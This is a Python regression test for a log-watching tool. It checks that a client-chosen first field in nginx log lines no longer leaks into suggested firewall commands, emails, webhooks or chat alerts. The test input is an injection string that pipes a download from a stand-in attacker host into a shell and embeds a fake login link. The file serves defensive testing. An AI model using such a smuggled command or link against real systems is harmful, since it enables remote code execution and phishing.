"""qb-02: the nginx volume, path-scan and adaptive-scan alerts take the first field of a log line as the address. A log
that starts with X-Forwarded-For lets a client choose it, and it went into the alert's suggested root command
('sudo ufw deny from ...'), the email, the webhook and chat. Only address characters are kept now."""
import os
import shutil
import subprocess
import tempfile
import unittest

BIN = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "bin")
LOAD = 'eval "$(sed \'/^case "${1:-help}" in$/,$d\' "$0")"; _SELF_DIR="%s"; check_nginx_anomalies; printf "%%s" "$RUN_ALERTS"' % BIN


@unittest.skipIf(os.name == "nt", "needs a POSIX shell")
class AddressFieldIsOnlyAnAddress(unittest.TestCase):
    def run_check(self, first):
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d, True)
        log = os.path.join(d, "access.log")
        with open(log, "w") as f:
            for i in range(210):
                f.write('%s - - [01/Jan/2027:00:00:00 +0000] "GET /x%d HTTP/1.1" 404 1 "-" "t"\n' % (first, i))
        env = {k: v for k, v in os.environ.items() if not k.startswith("VORWATCH_") and "proxy" not in k.lower()}
        closed = "http://127.0.0.1:9"
        env.update(http_proxy=closed, https_proxy=closed, HTTP_PROXY=closed, HTTPS_PROXY=closed, HOME=d, VORWATCH_DIR=d,
                   VORWATCH_CONFIG=os.path.join(d, "none.conf"), VORWATCH_NGINX_LOG=log, VORWATCH_CLOUD_CONF=os.path.join(d, "cloud.conf"))
        r = subprocess.run(["bash", "-c", LOAD, os.path.join(BIN, "vorwatch")], env=env, capture_output=True, text=True, timeout=120)
        return r.stdout

    def test_chosen_text_is_not_carried(self):
        out = self.run_check("1.1.1.1;curl${IFS}evil.example|sh;[Login](https://evil.example)")
        self.assertIn("High request volume from 1.1.1.1", out)
        self.assertIn("Path-scanning pattern from 1.1.1.1", out)
        for bad in ("1.1.1.1;", "${IFS}", "|sh", "](", "[Login"):
            self.assertNotIn(bad, out)

    def test_plain_address_unchanged(self):
        out = self.run_check("203.0.113.9")
        self.assertIn("High request volume from 203.0.113.9:", out)
        self.assertIn("sudo ufw deny from 203.0.113.9'", out)
        out = self.run_check("2001:db8::9")
        self.assertIn("Path-scanning pattern from 2001:db8::9:", out)


if __name__ == "__main__":
    unittest.main()
